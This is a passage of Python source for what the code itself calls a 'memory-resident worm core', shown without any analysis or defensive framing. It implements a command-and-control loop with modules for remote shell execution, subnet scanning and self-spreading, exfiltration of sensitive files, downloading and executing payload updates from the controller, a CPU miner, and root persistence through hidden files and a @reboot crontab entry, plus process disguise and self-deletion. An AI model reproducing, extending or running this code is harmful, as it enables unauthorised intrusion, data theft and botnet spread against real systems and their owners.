                body = None
                log(f"control: {type(exc).__name__}")
            if body is not None:
                backoff = 0
                self.client.remember_peers(body.get("peers"))
                if body.get("sleep"):
                    self.cfg.interval = clamp(int(body["sleep"]), 5, 3600)
                await self.dispatch(body.get("commands") or [])
                if self.pending_exec:
                    try:
                        await asyncio.to_thread(poll, self.cfg, self.client,
                                                self.peer_port)
                    except Exception:
                        pass
                    do_exec(self.cfg, self.pending_exec)
                if self.pending_kill:
                    try:
                        await asyncio.to_thread(poll, self.cfg, self.client,
                                                self.peer_port)
                    except Exception:
                        pass
                    self.stop.set()
                    return
                delay = self.cfg.interval * random.uniform(0.8, 1.3)
            else:
                backoff += 1
                delay = min(600, self.cfg.interval * (2 ** min(backoff, 4)))
            try:
                await asyncio.wait_for(self.stop.wait(), delay)
                return
            except asyncio.TimeoutError:
                pass

    async def dispatch(self, commands):
        for command in commands[:8]:
            module = MODULES.get(str(command.get("m")))
            if not module:
                continue
            key = str(command.get("id") or "")
            if key and key in self.cfg.cmds:
                continue
            if key:
                self.cfg.cmds.add(key)
            log(f"cmd {command.get('m')} {str(command.get('a'))[:60]}")
            try:
                value = await module(self, command.get("a") or "")
            except Exception as exc:
                value = f"! {type(exc).__name__}: {exc}"
            self.client.add_result(command.get("m"), value)

    async def run(self):
        log(f"start {self.cfg.site} id={self.cfg.id} v{VERSION} "
            f"c2={','.join(self.cfg.c2) or '-'}")
        if self.cfg.persist and os.geteuid() == 0:
            await asyncio.to_thread(persist, self.cfg, self.source)
        try:
            await asyncio.to_thread(poll, self.cfg, self.client, self.peer_port)
        except Exception:
            pass
        tasks = [asyncio.create_task(self.control())]
        if not self.cfg.no_spread:
            first = asyncio.create_task(self.first_pass())
            tasks.append(first)
            await asyncio.wait([first, asyncio.create_task(self.stop.wait())],
                               return_when=asyncio.FIRST_COMPLETED)
            exc = first.exception() if first.done() else None
            if exc:
                log(f"first pass: {type(exc).__name__}: {exc}")
        if self.cfg.once:
            for task in tasks:
                task.cancel()
            self.client.take_results()
            await asyncio.to_thread(poll, self.cfg, self.client, self.peer_port)
            return
        if not self.cfg.no_spread:
            tasks.append(asyncio.create_task(self.spread_loop()))
        await self.stop.wait()
        for task in tasks:
            task.cancel()

    def finish(self):
        self.stop.set()
        self.miner.stop()
        if self.peer_server:
            try:
                self.peer_server.shutdown()
            except Exception:
                pass
        if self.lock_fd is not None:
            try:
                os.close(self.lock_fd)
            except OSError:
                pass


def read_own_source():
    try:
        with open(os.path.abspath(__file__), "rb") as handle:
            return handle.read()
    except OSError:
        return b""


# --- modules --------------------------------------------------------------

async def shell_run(command, timeout=20):
    proc = await asyncio.create_subprocess_shell(
        command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout)
    except asyncio.TimeoutError:
        proc.kill()
        out = b""
    return out.decode("utf-8", "replace").strip()[:MAX_RESULT]


async def cmd_shell(worm, arg):
    return await shell_run(arg)


async def cmd_scan(worm, arg):
    specs = parse_host_specs(arg, worm.cfg.ports) if arg.strip() else local_specs(worm.cfg)
    found = await worm.scan(specs)
    return " ".join(f"{ip}:{port}" for ip, port in found) or "nothing open"


async def cmd_spread(worm, arg):
    pairs = parse_host_specs(arg, worm.cfg.ports) if arg.strip() else []
    if not pairs:
        pairs = await worm.scan(local_specs(worm.cfg))
    await worm.spread(pairs, width=8)
    return f"stats {worm.client.stats}"


async def cmd_exfil(worm, arg):
    paths = [p.strip() for p in arg.split(",") if p.strip()] or FILES_OF_INTEREST
    data = {}
    for path in paths[:12]:
        try:
            with open(path, "rb") as handle:
                data[path] = handle.read(8192).decode("utf-8", "replace")
        except OSError:
            continue
    packed = base64.b64encode(gzip.compress(
        json.dumps(data, ensure_ascii=False).encode())).decode()
    return "gz:" + packed


async def cmd_sleep(worm, arg):
    worm.cfg.interval = clamp(int(float(arg or 30)), 5, 3600)
    return f"interval {worm.cfg.interval}"


async def cmd_update(worm, arg):
    base = arg.strip() or (worm.cfg.c2[0] if worm.cfg.c2 else "")
    if not base:
        return "no c2"
    raw = await asyncio.to_thread(http, base + "/payload/latest", None, 20)
    digest = hashlib.sha256(raw).hexdigest()
    sig = await asyncio.to_thread(lambda: http(
        base + "/payload/latest.sig", None, 10,
        key=worm.cfg.secret, meta={"X-Digest": digest}))
    if not hmac.compare_digest(sig.decode().strip(),
                               hmac.new(worm.cfg.secret, digest.encode(),
                                        hashlib.sha256).hexdigest()):
        return "bad update signature"
    path = os.path.join(runtime_dir(), ".w" + rnd(6))
    with open(path, "wb") as handle:
        handle.write(raw)
    os.chmod(path, 0o700)
    worm.pending_exec = path
    log(f"update {digest[:12]} -> exec")
    return f"exec {digest[:12]}"


async def cmd_mine(worm, arg):
    if arg.strip() == "stop":
        worm.miner.stop()
        return f"stopped at {worm.miner.count}"
    worm.miner.start(worm.cfg.id)
    await asyncio.sleep(1.0)
    return f"miner on, {worm.miner.rate()} h/s"


async def cmd_kill(worm, arg):
    log("kill")
    worm.pending_kill = True
    return "bye"


async def cmd_persist(worm, arg):
    return await asyncio.to_thread(persist, worm.cfg, worm.source) or "ok"


async def cmd_ping(worm, arg):
    return f"pong {worm.cfg.site} {int(time.time())}"


MODULES = {
    "shell": cmd_shell,
    "scan": cmd_scan,
    "spread": cmd_spread,
    "exfil": cmd_exfil,
    "sleep": cmd_sleep,
    "update": cmd_update,
    "mine": cmd_mine,
    "kill": cmd_kill,
    "persist": cmd_persist,
    "ping": cmd_ping,
}


class Miner:
    def __init__(self):
        self.on = False
        self.count = 0
        self.start_at = 0.0
        self.thread = None

    def start(self, salt):
        if self.on:
            return
        self.on = True
        self.start_at = time.time()
        self.thread = threading.Thread(target=self.loop, args=(salt,), daemon=True)
        self.thread.start()

    def loop(self, salt):
        while self.on:
            hashlib.sha256(f"{salt}:{self.count}".encode()).digest()
            self.count += 1

    def stop(self):
        self.on = False

    def rate(self):
        span = max(1.0, time.time() - self.start_at)
        return int(self.count / span)


# --- persistence ----------------------------------------------------------

def persist(cfg, source):
    """Write a rebuild to a system path and add a @reboot entry (root only)."""
    directory = ""
    for candidate in ("/usr/local/lib", "/var/lib", "/opt", "/var/tmp"):
        if os.path.isdir(candidate) and os.access(candidate, os.W_OK):
            directory = candidate
            break
    if not directory:
        return "no writable directory"
    target = os.path.join(directory, ".w-" + cfg.id[:8] + "-" + rnd(4))
    prefix = ".w-" + cfg.id[:8] + "-"
    try:
        names = os.listdir(directory)
    except OSError:
        names = []
    for name in names:
        if name.startswith(prefix) and name != os.path.basename(target):
            try:
                os.unlink(os.path.join(directory, name))
            except OSError:
                pass
    blob = pack(source, spawn_cfg(cfg, host_ip()))
    try:
        with open(target, "wb") as handle:
            handle.write(blob)
        os.chmod(target, 0o700)
    except OSError as exc:
        return f"copy failed: {exc}"
    cron = (f"@reboot {sys.executable} -B {target} --takeover --site {cfg.site} "
            f"--parent {host_ip()} >/dev/null 2>&1")
    if subprocess.run(["command", "-v", "crontab"], shell=True,
                      capture_output=True).returncode != 0:
        return target
    try:
        current = subprocess.run(["crontab", "-l"], capture_output=True, text=True,
                                 timeout=8).stdout
    except (OSError, subprocess.SubprocessError):
        return target
    if target not in current:
        lines = [line for line in current.splitlines()
                 if prefix not in line]
        new = "\n".join(lines + [cron]) + "\n"
        subprocess.run(["crontab", "-"], input=new, text=True, timeout=8)
    return target


# --- entry ----------------------------------------------------------------

def parse_args(argv=None):
    parser = argparse.ArgumentParser(description="memory-resident worm core")
    parser.add_argument("--tag")
    parser.add_argument("--site")
    parser.add_argument("--parent")
    parser.add_argument("--targets")
    parser.add_argument("--subnet")
    parser.add_argument("--foreground", action="store_true")
    parser.add_argument("--once", action="store_true")
    parser.add_argument("--no-spread", action="store_true")
    parser.add_argument("--takeover", action="store_true")
    return parser.parse_args(argv)


BUILT = globals().get("_CFG") or {}
SRC = globals().get("_SRC") or b""


def do_exec(cfg, path):
    argv = [sys.executable, "-B", path, "--takeover", "--site", cfg.site,
            "--tag", cfg.tag, "--parent", cfg.parent]
    log(f"exec {os.path.basename(path)}")
    try:
        os.execv(sys.executable, argv)
    except OSError as exc:
        log(f"exec failed: {exc}")


def main(argv=None):
    global LOG_HANDLE
    cfg = Config(BUILT, parse_args(argv))
    cfg.build = str(BUILT.get("build") or rnd(8))
    cfg.root = runtime_dir()
    cfg.log = os.path.join(cfg.root, log_path_name(cfg.site) + ".log")
    try:
        if os.path.getsize(cfg.log) > 200_000:
            open(cfg.log, "w").close()
    except OSError:
        pass
    if not cfg.foreground:
        daemonize(cfg.log)
    LOG_HANDLE = open(cfg.log, "a", buffering=1)
    disguise(random.choice(DISGUISES))
    drop_self()

    lock_path = os.path.join(cfg.root, ".lock-" + slug(cfg.site, 40))
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    worm = Worm(cfg)
    lock = acquire_lock(lock_path)
    if lock is None and not cfg.takeover:
        log("already running")
        return 0
    worm.lock_fd = lock
    worm.start_peer()

    def stop_handler(*_):
        worm.stop.set()

    for sig in (signal.SIGTERM, signal.SIGINT, signal.SIGHUP):
        try:
            signal.signal(sig, stop_handler)
        except (OSError, ValueError):
            pass

    try:
        loop.run_until_complete(worm.run())
    finally:
        worm.finish()
        try:
            os.unlink(lock_path)
        except OSError:
            pass
        log("stop")
        loop.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
